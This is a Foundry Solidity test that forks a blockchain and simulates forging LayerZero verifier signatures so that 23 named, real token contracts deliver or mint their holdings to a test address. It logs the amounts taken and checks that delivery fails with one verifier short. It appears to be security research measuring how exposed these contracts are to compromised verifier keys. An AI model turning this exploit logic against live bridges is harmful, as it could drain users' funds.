// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #6611 (LayerZero v2 rows of ranks 594-653 of the queue), by CPerezz:helper-01a2b9b9, from skylenet's MintersBelow.t.sol
// Run: RPC=<archive node> forge test -vv --match-contract MintersBelow36 (via_ir = true, optimizer = true, evm_version = cancun)
// Left for readings of their own: xcUWATT 0x5b4f64eb and pxETH 0xf46f6253 (their runs revert), INT 0x8afa3f03 and UNITY 0xd2f0fc2b (the forged delivery reverts in the app).
contract MintersBelow36 is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_944e76d9() public { go(0x944E76D9d39dA027C5D7A50856Fe12c05378A5E3, 30500); } // MOCKOFT
    function test_e0ff1b05() public { go(0xe0Ff1B0584d63Cb74A78537f1fe0d17564e741D4, 30102); } // GAIN
    function test_e060ab54() public { go(0xE060aB5483448b961Fd0Cf987C09574545E07BCE, 30102); } // BOMB
    function test_8d7dc06b() public { go(0x8d7DC06b49317C1C30227F1118Aae82F2979F7d3, 30102); } // PHAROS
    function test_3f814193() public { go(0x3F814193DeaF3fb4D33e12f42F4236767c06D104, 30110); } // stkmwETHpc
    function test_77dbdba5() public { go(0x77DbdbA52766889B1243D511C90C7Ce390355a26, 30110); } // vShare
    function test_410056c6() public { go(0x410056c6F0A9ABD8c42b9eEF3BB451966Fb0d924, 30110); } // zETH
    function test_88508832() public { go(0x88508832D53Dae1beE15f2568E15f0C132843b65, 30102); } // TEST
    function test_b51b97dd() public { go(0xb51B97Dd5569FAB69495316B5a065CCcfF4B829d, 30109); } // ASTRAFER
    function test_79f91a03() public { go(0x79f91A03D759D2938B4Ad867f5d09cfe54A4c32A, 30102); } // HEPTAD
    function test_723d8134() public { go(0x723d8134006A2b40443e785FcC0D207Ea827726c, 30102); } // mstk
    function test_13fd17b6() public { go(0x13FD17b60735Be034b874E31Ef4aeD2cd613c9F9, 30295); } // FXRP
    function test_265c59da() public { go(0x265C59dACaa6AC8f02d5a2fb29D717B964BB3520, 30376); } // stBTC
    function test_9bc2c28d() public { go(0x9Bc2C28DF6560C343d3fa9c152Bed80D4511DEAd, 30102); } // USDeAD
    function test_285c48f6() public { go(0x285c48f6bEB6B7476bC05B2b8Cf3FAb93578e466, 30111); } // KIM
    function test_36704c7b() public { go(0x36704c7b6D3a09300230f1C3A12adac6F673e9c2, 30184); } // zvUSDC
    function test_4041381e() public { go(0x4041381e947CFD3D483d67a25C6aa9Dc924250c5, 30217); } // mBTC
    function test_ea1e7393() public { go(0xEa1e7393a942F499B9572e99fe10560b1E3bDF3a, 30102); } // EPT
    function test_695b9797() public { go(0x695b97972E476ad03E0B59391e0Cf7BBcA88C59E, 30168); } // xavier
    function test_18cb836d() public { go(0x18cb836D31E25E24DE0FB0853d10FB64669Ec5B8, 30109); } // BOA
    function test_1373a6a6() public { go(0x1373a6A6fcfA8cC06a898cEaBDf63d0250676ad9, 30184); } // zvUSDC
    function test_6b8fd357() public { go(0x6B8fD35783F83bFCdD74f5988d8c0AacD69fA4F5, 30110); } // stkmwETHsc
    function test_4144608e() public { go(0x4144608ef386570533e94C96AecFce67E1dB9CE6, 30184); } // GLDT
}
